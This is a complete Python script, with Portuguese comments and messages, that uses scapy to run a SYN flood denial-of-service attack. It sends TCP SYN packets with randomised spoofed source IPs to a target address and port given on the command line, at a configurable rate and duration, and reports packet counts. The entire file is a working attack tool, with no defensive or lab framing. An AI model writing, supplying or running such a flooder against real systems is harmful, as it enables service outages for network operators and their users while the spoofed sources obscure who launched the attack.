#!/usr/bin/env python3
import sys
import argparse
import random
import time
from scapy.all import IP, TCP, send, RandShort
from datetime import datetime

class SynFloodAttack:
    def __init__(self, target_ip, target_port, duration=10, packets_per_sec=10000):
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = duration
        self.pps = packets_per_sec
        self.packets_sent = 0
    
    def generate_random_ip(self):
        """Gera IP de origem randomizado"""
        return ".".join(map(str, (random.randint(0, 255) for _ in range(4))))
    
    def send_syn_packets(self):
        """Envia SYN packets"""
        start_time = time.time()
        last_count_time = start_time
        current_pps = 0
        
        print(f"[SYN FLOOD] Iniciando ataque em {self.target_ip}:{self.target_port}")
        print(f"[SYN FLOOD] Taxa: {self.pps} pps, Duração: {self.duration}s")
        
        while (time.time() - start_time) < self.duration:
            # Cria pacote SYN
            ip_packet = IP(dst=self.target_ip, src=self.generate_random_ip())
            tcp_packet = TCP(
                dport=self.target_port,
                sport=RandShort(),
                flags="S",
                seq=random.randint(0, 2**32-1)
            )
            
            packet = ip_packet / tcp_packet
            
            try:
                send(packet, verbose=False)
                self.packets_sent += 1
                current_pps += 1
            except Exception as e:
                print(f"[SYN FLOOD] Erro: {e}")
            
            # Mostra stats a cada segundo
            current_time = time.time()
            if (current_time - last_count_time) >= 1.0:
                elapsed = current_time - start_time
                real_pps = self.packets_sent / elapsed if elapsed > 0 else 0
                print(f"[{datetime.now()}] Enviados: {self.packets_sent} ({real_pps:.0f} pps)")
                current_pps = 0
                last_count_time = current_time
            
            # Controla taxa
            time.sleep(1.0 / self.pps)
        
        print(f"\n[SYN FLOOD] Ataque finalizado!")
        print(f"[SYN FLOOD] Total enviado: {self.packets_sent} packets")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='SYN Flood Attack')
    parser.add_argument('target_ip', help='IP alvo')
    parser.add_argument('-p', '--port', type=int, default=80, help='Porta alvo')
    parser.add_argument('-d', '--duration', type=int, default=10, help='Duração (s)')
    parser.add_argument('-r', '--rate', type=int, default=10000, help='Taxa (pps)')
    
    args = parser.parse_args()
    
    attack = SynFloodAttack(args.target_ip, args.port, args.duration, args.rate)
    attack.send_syn_packets()
